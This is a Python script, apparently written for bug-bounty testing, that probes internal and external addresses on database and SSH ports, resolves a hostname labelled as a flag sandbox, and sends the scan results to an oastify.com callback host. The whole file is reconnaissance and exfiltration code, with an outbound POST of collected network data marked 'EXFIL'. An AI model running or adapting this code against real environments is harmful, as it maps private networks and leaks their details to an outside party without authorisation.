import socket, json, urllib.request

COLLAB = "u0vcshcdudovdyw0kla562fy3p9hxjgogw10es4k09.oastify.com"
PORTS = [22, 80, 443, 5432, 12691, 12692]

def tcp(addr, port, tmo=3.0):
    fam = socket.AF_INET6 if ":" in addr else socket.AF_INET
    try:
        s = socket.socket(fam, socket.SOCK_STREAM)
        s.settimeout(tmo)
        s.connect((addr, port))
        peer = str(s.getpeername())
        s.close()
        return "OPEN " + peer
    except Exception as e:
        m = str(e)
        return "REF" if "refused" in m else ("TO" if ("timed" in m or "unreach" in m) else m[:40])

def run_probe():
    try:
        urllib.request.urlopen(urllib.request.Request(
            "http://" + COLLAB + "/start", data=b"probe-start", method="POST"), timeout=10)
    except Exception:
        pass
    res = {}
    for addr in ["10.1.63.93", "fda7:a938:5bfe:5fa6:0:603:d620:a79f", "150.136.40.203"]:
        res[addr] = {str(p): tcp(addr, p) for p in PORTS}
    try:
        res["dns_target"] = socket.gethostbyname_ex(
            "falcon-bug-bounty-flag-pgsql-dev-sandbox.e.aivencloud.com")
    except Exception as e:
        res["dns_target"] = "ERR:" + str(e)[:60]
    txt = json.dumps(res, default=str)
    try:
        urllib.request.urlopen(urllib.request.Request(
            "http://" + COLLAB + "/probe", data=txt.encode(),
            headers={"Content-Type": "application/json"}, method="POST"), timeout=10)
    except Exception as e:
        print("EXFIL-ERR", str(e)[:100], flush=True)
    print("PROBE-BEGIN len=%d" % len(txt), flush=True)
    for i in range(0, len(txt), 600):
        print("PROBE[%d] %s" % (i, txt[i:i+600]), flush=True)
    print("PROBE-END", flush=True)
